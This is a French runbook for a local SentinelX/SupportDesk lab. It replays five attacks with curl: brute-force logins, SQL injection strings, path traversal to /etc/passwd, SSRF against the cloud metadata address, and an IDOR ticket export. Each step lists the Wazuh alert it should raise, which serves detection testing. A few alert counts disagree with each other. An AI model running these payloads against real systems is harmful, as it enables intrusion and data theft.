# Runbooks d'exécution — SentinelX / SupportDesk

Un **runbook par scénario** : commandes exécutables, observation attendue dans les logs, et
alerte Wazuh constatée. Ces runbooks exécutent les [Attack Plans](attack-plans.md).

- **Rejeu complet** : `bash attacks/run-attacks.sh`
- **Vérification des alertes** : dashboard Wazuh, filtre `rule.id:1001*` (période *Last 15
  minutes*), ou côté manager :
  `docker exec single-node-wazuh.manager-1 grep '"id":"1001' /var/ossec/logs/alerts/alerts.json`

Les commandes supposent l'application lancée sur `http://localhost:3000` et Wazuh démarré.
L'IP d'attaquant est fixée par l'en-tête `X-Forwarded-For`.

## Pré-requis — sessions authentifiées

Les scénarios 2, 3, 5 nécessitent une session utilisateur ; le scénario 4 une session admin.

```bash
# Session utilisateur -> cookies.txt
curl -s -o /dev/null -c cookies.txt -X POST http://localhost:3000/login \
  --data "email=jdupont@supportdesk.local&password=User_123"

# Session administrateur -> admin.txt
curl -s -o /dev/null -c admin.txt -X POST http://localhost:3000/login \
  --data "email=admin@supportdesk.local&password=Admin_123"
```

---

## Runbook 1 — Brute force

**Commandes** — 6 échecs de connexion depuis la même IP :

```bash
for i in $(seq 1 6); do
  curl -s -o /dev/null -X POST http://localhost:3000/login \
    -H "X-Forwarded-For: 198.51.100.7" \
    --data "email=admin@supportdesk.local&password=wrong$i"
done
```

**Observation (log)** — 6 lignes `auth_failure`, `source_ip` = `198.51.100.7`,
`status_code` 401.

**Alerte constatée** — 6× `100101` (niveau 5) puis **`100102`** (niveau 10,
T1110.001) au 5ᵉ échec. ✅ Conforme au critère de succès.

---

## Runbook 2 — Injection SQL

**Commandes** (session `cookies.txt`) :

```bash
# a) Contournement de filtre -> 100103
curl -s -o /dev/null -b cookies.txt -X POST http://localhost:3000/tickets/search \
  -H "X-Forwarded-For: 203.0.113.66" --data "search=x' OR '1'='1"

# b) UNION mal formé (casse la requête -> 500) -> 100109
curl -s -o /dev/null -b cookies.txt -X POST http://localhost:3000/tickets/search \
  -H "X-Forwarded-For: 203.0.113.66" --data "search=x' UNION SELECT 1,2,3,4,5,6,7,8,9--"
```

**Observation (log)** — (a) `ticket_search` avec `body=search=x' OR '1'='1`,
`status_code` 200 ; (b) `server_error`, `status_code` 500.

**Alerte constatée** — (a) **`100103`** (niveau 10, T1190) ; (b) **`100109`**
(niveau 12). ✅ Conforme.

---

## Runbook 3 — Path traversal

**Commande** (session `cookies.txt`) :

```bash
curl -s -o /dev/null -b cookies.txt \
  -H "X-Forwarded-For: 203.0.113.70" \
  "http://localhost:3000/kb/view?doc=../../../../../../etc/passwd"
```

**Observation (log)** — `kb_view`, `query=doc=../../../../../../etc/passwd`.

**Alerte constatée** — **`100104`** (niveau 10, T1083). ✅ Conforme.

---

## Runbook 4 — SSRF

**Commande** (session `admin.txt`) :

```bash
curl -s -o /dev/null -b admin.txt -X POST http://localhost:3000/admin/fetch \
  -H "X-Forwarded-For: 203.0.113.90" \
  --data "url=http://169.254.169.254/latest/meta-data/"
```

**Observation (log)** — `admin_fetch`, `body=url=http://169.254.169.254/latest/meta-data/`.

**Alerte constatée** — **`100105`** (niveau 12, T1190). ✅ Conforme.

---

## Runbook 5 — Exfiltration massive (IDOR)

**Commandes** (session `cookies.txt`) — export de 8 tickets depuis la même IP :

```bash
for id in $(seq 1 8); do
  curl -s -o /dev/null -b cookies.txt \
    -H "X-Forwarded-For: 203.0.113.80" \
    "http://localhost:3000/tickets/$id/export"
done
```

**Observation (log)** — lignes `ticket_export` avec `ticket_owner` ≠ `user` (ex. `user`
`jdupont`, `ticket_owner` `mmartin`).

**Alerte constatée** — 7× `100106` (niveau 5) puis **`100107`** (niveau 10, T1213) au
6ᵉ export. ✅ Conforme.

---

## Récapitulatif de la dernière exécution

| Scénario | Règle corrélée | Alertes atomiques | Alerte finale | Résultat |
|---|---|---|---|---|
| Brute force | 100102 | 6× 100101 | 1× 100102 | ✅ |
| Injection SQL | — | 2× 100103 | 1× 100109 | ✅ |
| Path traversal | — | 1× 100104 | — | ✅ |
| SSRF | — | 1× 100105 | — | ✅ |
| Exfiltration (IDOR) | 100107 | 7× 100106 | 1× 100107 | ✅ |

Tous les scénarios déclenchent l'alerte attendue en moins d'1 minute.
